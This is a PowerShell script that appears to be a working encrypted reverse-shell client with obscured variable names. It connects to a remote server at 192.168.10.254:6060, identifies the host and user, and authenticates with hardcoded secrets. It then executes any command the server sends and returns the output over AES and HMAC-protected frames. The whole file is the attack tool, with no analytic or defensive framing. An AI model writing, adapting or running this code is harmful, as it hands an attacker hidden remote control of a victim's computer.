
Start-Sleep -Seconds 1
$SvIp = "192.168.10.254"
$SvPrt = 6060

$TpMio = 60
$InCts = Get-Date
$Clnts = $null
$Stlmk = New-Object object

$SlsAk = [byte[]](84,115,232,240,179,140,155,65,237,191,167,208,245,236,168,221,116,53,194,20,11,20,83,45,15,246,229,185,89,230,8,164)
$Hlcts = [System.Text.Encoding]::UTF8.GetBytes("M!Cl@ve_$uper$ecReta.3986+/*~")
$ATkls = "L0l@poLu$a.3986+/*~"

function Marcos {
    param([string]$Toxt)
    $SlcCts = [System.Security.Cryptography.Aes]::Create()
    $SlcCts.KeySize = 256; $SlcCts.Mode = [System.Security.Cryptography.CipherMode]::CBC; $SlcCts.Padding = [System.Security.Cryptography.PaddingMode]::PKCS7; $SlcCts.Key = $SlsAk; $SlcCts.GenerateIV()
    try { $Global:MultGenIV = $SlcCts.IV; $Bytos = [System.Text.Encoding]::UTF8.GetBytes($Toxt); $Enc = $SlcCts.CreateEncryptor(); try { return $Enc.TransformFinalBlock($Bytos, 0, $Bytos.Length) } finally { $Enc.Dispose() } }
    finally { $SlcCts.Dispose() }
}

function Marcus {
    param([string]$Texto)
    $NsBts = Marcos $Texto; $ivLocal = [byte[]]$Global:MultGenIV
    $Envls = New-Object byte[] ($ivLocal.Length + $NsBts.Length)
    [Array]::Copy($ivLocal, 0, $Envls, 0, 16); [Array]::Copy($NsBts, 0, $Envls, 16, $NsBts.Length)
    $Mahcts = New-Object System.Security.Cryptography.HMACSHA256
    try { $Mahcts.Key = $Hlcts; $RdStls = $Mahcts.ComputeHash($Envls) } finally { $Mahcts.Dispose() }
    $Evr = New-Object byte[] ($Envls.Length + $RdStls.Length)
    [Array]::Copy($Envls, 0, $Evr, 0, $Envls.Length); [Array]::Copy($RdStls, 0, $Evr, $Envls.Length, $RdStls.Length)
    return $Evr
}

function Manus {
    param([byte[]]$Buffer, [int]$LnGts)
    if ($LnGts -lt 49) { throw "Trama Demasiado Corta Para Validar HMAC/IV." }
    $RdStls = New-Object byte[] 32; [Array]::Copy($Buffer, $LnGts - 32, $RdStls, 0, 32)
    $Datos = New-Object byte[] ($LnGts - 32); [Array]::Copy($Buffer, 0, $Datos, 0, $LnGts - 32)
    $IV = New-Object byte[] 16; [Array]::Copy($Datos, 0, $IV, 0, 16)
    $Cphr = New-Object byte[] ($Datos.Length - 16); [Array]::Copy($Datos, 16, $Cphr, 0, $Cphr.Length)
    $Mahcts = New-Object System.Security.Cryptography.HMACSHA256
    try { $Mahcts.Key = $Hlcts; $AmFir = $Mahcts.ComputeHash($Datos) } finally { $Mahcts.Dispose() }
    if (-not [System.Linq.Enumerable]::SequenceEqual($RdStls, $AmFir)) { throw "Mensaje Alterado." }
    $SlcCts = [System.Security.Cryptography.Aes]::Create()
    $SlcCts.KeySize = 256; $SlcCts.Mode = [System.Security.Cryptography.CipherMode]::CBC; $SlcCts.Padding = [System.Security.Cryptography.PaddingMode]::PKCS7; $SlcCts.Key = $SlsAk; $SlcCts.IV = $IV
    try { $Dec = $SlcCts.CreateDecryptor(); try { return [System.Text.Encoding]::UTF8.GetString($Dec.TransformFinalBlock($Cphr, 0, $Cphr.Length)) } finally { $Dec.Dispose() } }
    finally { $SlcCts.Dispose() }
}

function Rd-Ect {
    param([System.IO.Stream]$SntGls, [int]$Cnuts)
    $buf = New-Object byte[] $Cnuts; $LcSts = 0
    while ($LcSts -lt $Cnuts) { $Aralst = $SntGls.Read($buf, $LcSts, $Cnuts - $LcSts); if ($Aralst -le 0) { return $null }; $LcSts += $Aralst }
    return $buf
}

function Snd-Fmd {
    param([System.IO.Stream]$SntGls, [byte[]]$Plds, [object]$LmJs)
    $LnBts = [System.BitConverter]::GetBytes([int32]$Plds.Length)
    if ([System.BitConverter]::IsLittleEndian) { [Array]::Reverse($LnBts) }
    [System.Threading.Monitor]::Enter($LmJs)
    try { $SntGls.Write($LnBts, 0, 4); $SntGls.Write($Plds, 0, $Plds.Length); $SntGls.Flush() }
    finally { [System.Threading.Monitor]::Exit($LmJs) }
}

function Rcv-Fmd {
    param([System.IO.Stream]$SntGls)
    $hdr = Rd-Ect -SntGls $SntGls -Cnuts 4
    if ($null -eq $hdr) { return $null }
    if ([System.BitConverter]::IsLittleEndian) { [Array]::Reverse($hdr) }
    $len = [System.BitConverter]::ToInt32($hdr, 0)
    if ($len -le 0 -or $len -gt 67108864) { throw "Longitud de Trama Invalida: $len" }
    return (Rd-Ect -SntGls $SntGls -Cnuts $len)
}

while ($true) {
    try {
        $Clnts = New-Object System.Net.Sockets.TcpClient
        $Clnts.Client.SetSocketOption([System.Net.Sockets.SocketOptionLevel]::Socket, [System.Net.Sockets.SocketOptionName]::KeepAlive, $true)
        $Clnts.Connect($SvIp, $SvPrt)
        break
    }
    catch {
        if (((Get-Date) - $InCts).TotalSeconds -ge $TpMio) {
            Start-Sleep -Seconds 3
            [Console]::WriteLine("[!] Bye Bye.")
            if ($Clnts) { try { $Clnts.Close(); $Clnts.Dispose() } catch {} }
            Stop-Process -Id $PID -Force
        }
        Start-Sleep -Seconds 1
    }
}

$SntGls = $Clnts.GetStream()

$Nobr = "$env:COMPUTERNAME-$env:USERNAME"
Snd-Fmd -SntGls $SntGls -Plds (Marcus "HELLO|$Nobr|275730018") -LmJs $Stlmk

$FmChlgs = Rcv-Fmd -SntGls $SntGls
if ($null -eq $FmChlgs) { $Clnts.Close(); exit }
$ChlGm = Manus $FmChlgs $FmChlgs.Length
if ($ChlGm -notmatch "^CHALLENGE\|(.+)$") { [Console]::WriteLine("[!] Challenge Invalido"); $Clnts.Close(); exit }
$ChLnGts = $Matches[1]

$Ashls = [System.Security.Cryptography.SHA256]::Create()
try { $HsBts = $Ashls.ComputeHash([System.Text.Encoding]::UTF8.GetBytes($ATkls + $ChLnGts)) } finally { $Ashls.Dispose() }
$Hash = ($HsBts | ForEach-Object { $_.ToString("x2") }) -join ""

Snd-Fmd -SntGls $SntGls -Plds (Marcus "AUTH|$Hash") -LmJs $Stlmk

$FsmOk = Rcv-Fmd -SntGls $SntGls
if ($null -eq $FsmOk) { $Clnts.Close(); exit }
if ((Manus $FsmOk $FsmOk.Length) -ne "OK") { [Console]::WriteLine("[!] Servidor Rechazo Autenticacion"); $Clnts.Close(); exit }

function Nml-Cnd {
    param([string]$Gds)
    $t = $Gds.Trim()
    if ($t -match '^cd\s*\.\.$') { return "Set-Location .." }
    if ($t -match '^cd\s+(.+)$') { return "Set-Location $($Matches[1])" }
    return $Gds
}

try {
    while ($true) {
        $FrmMd = Rcv-Fmd -SntGls $SntGls
        if ($null -eq $FrmMd) { break }
        $Abts = Manus $FrmMd $FrmMd.Length

            $Rslts = ""
            try {
                [Console]::WriteLine("[+] Cnd Rcd: $Abts")
                $MdNm = Nml-Cnd -Gds $Abts
                $SpLBs = [ScriptBlock]::Create($MdNm)
                $Rslts = & $SpLBs 2>&1 | Out-String

            }
            catch { $Rslts = "[Error] $($_.Exception.Message)" }
     

        if ([string]::IsNullOrWhiteSpace($Rslts)) { $Rslts = " " }
        $Evr = Marcus $Rslts
        Snd-Fmd -SntGls $SntGls -Plds $Evr -LmJs $Stlmk
    }
}
catch { [Console]::WriteLine("[!] Bye Bye..!! $($_.Exception.Message)") }
finally {
    if ($SntGls) { try { $SntGls.Close(); $SntGls.Dispose() } catch {} }
    if ($Clnts) { try { $Clnts.Close(); $Clnts.Dispose() } catch {} }
}
